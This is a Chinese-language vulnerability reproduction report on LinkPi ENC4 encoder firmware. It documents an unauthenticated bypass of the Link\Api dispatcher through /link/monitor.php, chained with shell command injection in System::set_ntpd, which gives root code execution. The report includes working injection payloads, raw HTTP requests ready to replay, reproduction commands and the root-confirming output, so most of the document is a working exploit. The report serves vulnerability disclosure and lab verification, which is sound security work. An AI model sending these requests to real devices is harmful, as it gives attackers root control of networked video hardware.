# VULN-monitor-api-auth-bypass-rce —— LinkPi ENC4 (HI3531DV200) 20260930 `/link/monitor.php` Link\Api 分发器认证绕过 + `System::set_ntpd` 命令注入（root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC4 (HI3531DV200)（HI3531DV200，ARM64），固件 build **20260930**
  （镜像 digest：`sha256:e4e803943288a47cfc74af346fc48ebffe11ad0d9fd267d48686d3cf87d7a462`）
- 发现来源：本轮自审（`/link/webflex` 未 include `session.php` 的端点清单）
- 漏洞组件：`/link/webflex/link/monitor.php` → `Link\App::run()`（`link/app.php`）→ `Link\Api\*`；
  认证逻辑 `Link\Api\Verify::link_verify()`（`link/api/verify.php`）；sink `Link\Api\System::set_ntpd()`
  （`link/api/system.php` 第 128–152 行）
- 根因：`link_verify()` 只在请求带 `verify=true`（HTTP Digest）或 `login=true`（会话 L/P/H 哈希）时才校验；
  两者都不带时函数直接返回，不抛异常。nginx 把正常的 UI 路由 `/link/<Class>/<func>` 重写为
  `monitor.php?class=..&func=..&verify=true&login=true`（`.htaccess`），因此正常路由是 401；
  直接请求 `/link/monitor.php?class=System&func=set_ntpd` 把 `verify/login` 参数省掉即绕过认证。
- 触发：未认证 `POST /link/monitor.php?class=System&func=set_ntpd`，JSON body
  `{"server":"127.0.0.1; id > /link/config/rce.txt; #","sync":true}`
  → `exec('/usr/sbin/ntpd -p '.$ntp['server'])`（`server` 来自 body，经 `ntp.json` 键白名单后拼接，无转义）
- 可观察现象：
  - 对照 1：未认证 `GET /dashboard.php` → 302 `/login.php`（`session.php` 门存在）
  - 对照 2：触发前 `GET /config/rce.txt` → 404
  - 对照 3：走正常门 `POST /link/System/set_ntpd`（带 verify/login）→ **401** `{"status":"error","msg":"认证失败"}`
  - 触发：`POST /link/monitor.php?class=System&func=set_ntpd` → **200** `{"status":"success","msg":"执行完成"}`
  - 读回：`GET /config/rce.txt`（nginx `/config/` 无认证 alias）→ **200** `uid=0(root) gid=0(root) groups=0(root)`
  - 来源：容器内 `/proc/net/tcp`（同一次注入读出）`ESTABLISHED` `050011AC:0050 0141A8C0:...` →
    本地 172.17.0.5:80 ← 对端 **192.168.65.1**（非回环）
- 证据：`evidence/VULN-monitor-api-auth-bypass-rce.pcap`（90 帧）、`poc/VULN-monitor-api-auth-bypass-rce.py`、本报告
- 估计严重度：CWE-306（关键功能缺失认证）+ CWE-78（OS 命令注入），CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**（php-fpm `-R` 以 root 运行）

## 2. 前置条件与边界

- 需要的配置：无（出厂 `service.json` `php=true`、`nginx=true`）。
- 触发条件：访问 Web 端口 80；`monitor.php` 位于 web root，nginx `location ~\.php$` 可达。
- 同类面（同一根因，未单独当新条目）：
  - `Link\Api\System::set_sys_date()`：`exec("/link/bin/rtc -s time ".$time1." '".$time2."'")`，
    `$time1` 直接来自 `sysDate`，同样可注入（可经同一 `monitor.php` 绕过调用）。
  - 其余 `Link\Api\*` 方法（`set_network`、`mountDisk`、`Disk`/`Record`/`Stream` 等）都会因缺 `verify/login`
    参数而绕过 `link_verify()`——本条目只实测了 `set_ntpd` 的 root RCE。
  - `Link\Api\Local::*` 另有 `REMOTE_ADDR == 127.0.0.1` 限制（本实验室来源 192.168.65.1，会被拒，未绕过）。
- 不覆盖：`set_sys_date` 的实测、其他 `Link\Api` 方法的逐条影响评估、ENC4v2/ENC4v3、其他 build。

## 3. 复现环境

- 固件/镜像同 `README.md` 的「复现环境」一节：
  - 固件 zip sha256 `6f6cc6eaaab4433c940123fa163f5dbd9e4b950f8c53375d0d5647a9bb530920`；
    `rootfs.ext4` sha256 `1a22f33b468f9a899e0994ec95dc1ac4293af7dfaaac36bc81664337cd8ef96d`（Android sparse v1.0，321,600,384 字节；解 sparse 后 raw 1,048,576,000 字节 sha256 `da6388fabe1755bf89d4ff5ad96570cb7a2b3d96d97997f2efcf8278a15bdcc5`）
  - 镜像 `linkpi-enc4:20260930`，digest `sha256:e4e803943288a47cfc74af346fc48ebffe11ad0d9fd267d48686d3cf87d7a462`
  - `docker run -itdP` 只发布 80/tcp；nginx/1.22.1、PHP/8.0.28、php-fpm `-R`（root）
- 相关源码摘录（固件原始文件，未修改）：
  - `link/api/verify.php`：`if($_REQUEST['verify'] == 'true'){...}` / `if($_REQUEST['login'] == 'true' && $login){...}`
  - `link/app.php`：`$class_name='Link\Api\\'.ucfirst($_REQUEST['class']);` 反射调用 `$_REQUEST['func']`
  - `link/api/system.php`：`exec('/usr/sbin/ntpd -p '.$ntp['server']);`（`$ntp['server']` 可被 body 覆盖）
  - `.htaccess`：`location /link {rewrite ^(.*)/link/([a-zA-Z0-9_]+)/([a-zA-Z0-9_]+)$ ...monitor.php?class=$2&func=$3&verify=true&login=true}`

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc4_h3v2_20260930 <image>
PORT=$(docker port linkpi_enc4_h3v2_20260930 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-monitor-api-auth-bypass-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-monitor-api-auth-bypass-rce \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 发出的 7 个请求（均带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 2 | `GET /config/rce.txt` | 404（对照） |
| 3 | `POST /link/System/set_ntpd`（正常门） | 401 `认证失败`（对照） |
| 4 | `POST /link/monitor.php?class=System&func=set_ntpd` `{"server":"127.0.0.1; id > /link/config/rce.txt; #","sync":true}` | 200 `status=success` |
| 5 | `GET /config/rce.txt` | 200 `uid=0(root) gid=0(root) groups=0(root)` |
| 6 | `POST /link/monitor.php?class=System&func=set_ntpd`（server 写 `/proc/net/tcp`） | 200 |
| 7 | `GET /config/rce_src.txt` | 200，`ESTABLISHED` 行 `050011AC:0050 0141A8C0:... 01` |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-7e3bad0949330b384cf347eb
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=0c4e8ff9ab6b275fd5c8eee6fd3bf522; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/rce.txt` → 404

```http
GET /config/rce.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-7e3bad0949330b384cf347eb
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：对照：正常受保护路由 `POST /link/System/set_ntpd` → 401（需要 Digest/会话）

```http
POST /link/System/set_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 30
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-7e3bad0949330b384cf347eb
Connection: close

{"server": "x", "sync": false}
```

**关键响应**：

```http
HTTP/1.1 401 Unauthorized
Content-Type: application/json
Set-Cookie: PHPSESSID=b4c6c7520916c1659540b6b11beea97c; path=/

{
    "data": "",
    "status": "error",
    "msg": "认证失败"
}
```

### 第 4 步：触发：未认证 `POST /link/monitor.php?class=System&func=set_ntpd`，`server` 注入到 `exec()` → 200 `success`

```http
POST /link/monitor.php?class=System&func=set_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-7e3bad0949330b384cf347eb
Connection: close

{"server": "127.0.0.1; id > /link/config/rce.txt; #", "sync": true}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=69b1f60457489e3a726bb2e391618553; path=/

{
    "data": "",
    "status": "success",
    "msg": "执行完成"
}
```

### 第 5 步：读回：`GET /config/rce.txt` → `uid=0(root)`

```http
GET /config/rce.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-7e3bad0949330b384cf347eb
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 6 步：来源：同一入口再写 `/proc/net/tcp` 到 `rce_src.txt`

```http
POST /link/monitor.php?class=System&func=set_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 86
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-7e3bad0949330b384cf347eb
Connection: close

{"server": "127.0.0.1; cat /proc/net/tcp > /link/config/rce_src.txt; #", "sync": true}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=d97421ff2adb34c7dd3f2bb4e94262a0; path=/

{
    "data": "",
    "status": "success",
    "msg": "执行完成"
}
```

### 第 7 步：读回：`GET /config/rce_src.txt`

```http
GET /config/rce_src.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-7e3bad0949330b384cf347eb
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  10: 0100007F:2328 0100007F:8018 01 00000000:00000008 00:00000000 00000000     0        0 453661860 1 000000006c818800 20 4 32 10 -1
  15: 0100007F:8018 0100007F:2328 01 00000000:00000000 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

### 5.1 PCAP

- `evidence/VULN-monitor-api-auth-bypass-rce.pcap`：**90 帧**；sha256 `92d509b5ca181e7f795d73a39304010a72762ee145b3c73d8bf98215766c4a77`
- nonce：`RV-7e3bad0949330b384cf347eb`（MANIFEST 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **7** 处）
- 抓包：iface `lo0`，filter `tcp port 57477`；时间窗 2026-12-20T02:23:39Z – 2026-12-20T02:23:39Z；`evidence/MAP.tsv` 已登记
- HTTP 摘要（`tshark -Y http`）：请求 7 条（帧 5/17/30/44/57/70/83）；响应 7 条（帧 7(302)/19(404)/33(401)/47(200)/59(200)/73(200)/85(200)）

### 5.2 关键响应 / 日志

- 正常门（PCAP 第 33 帧）：`HTTP/1.1 401`，`{"data":"","status":"error","msg":"认证失败"}`
- 绕过触发（PCAP 第 47 帧）：`HTTP/1.1 200`，`{"status":"success","msg":"执行完成"}`
- 读回（PCAP 第 59 帧，39 字节）：`uid=0(root) gid=0(root) groups=0(root)`
- 来源（PCAP 第 85 帧 `/proc/net/tcp`）：`050011AC:0050 0141A8C0:... 01` = 172.17.0.5:80 ← 192.168.65.1
- php-fpm 以 `-R -p /usr/php -c /usr/php/etc/php.ini` 启动（`service.sh` 原样），worker `user=root`

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | `GET /config/rce.txt` 触发前 | 404 | 404 |
| 对照 3 | `POST /link/System/set_ntpd`（verify/login 门） | 401 | 401 `认证失败` |
| 触发 | 直连 `monitor.php` 省略 verify/login | 200 `success` 且注入执行 | 200 `success`，读回 root id |
| 读回 | `GET /config/rce.txt` | 200 含 `uid=0(root)` | 200 `uid=0(root) gid=0(root) groups=0(root)` |
| 来源 | 容器 `/proc/net/tcp` | `ESTABLISHED` 对端非回环 | 192.168.65.1（本地 172.17.0.5:80） |

## 7. 没测 / 未成功的部分（如实边界）

- 未测 `set_sys_date` 注入（同根因）、`Link\Api\Local::*` 的 localhost 限制能否被绕过（未尝试）。
- 未逐个评估 `Link\Api` 其余方法在绕过认证后的影响（只证明 `set_ntpd` root RCE）。
- 未在真机（192.168.88.88）上跑；实验室容器与真机差异见 `README.md` 的「复现环境」一节。
- 宿主 pcap 两端为 127.0.0.1（Docker Desktop 端口转发），容器侧来源由 `/proc/net/tcp` 读回证明。
- 该漏洞是本轮审计发现，与同厂商 ENC1 机型上的 CVE-2026-155911/155912 不同端点、不同根因，未提交 CVE 编号。

## 8. 参考

- 固件 `/link/webflex/link/monitor.php`、`link/app.php`、`link/api/verify.php`、`link/api/system.php`、
  `/link/webflex/.htaccess`（20260930 rootfs 原始文件）
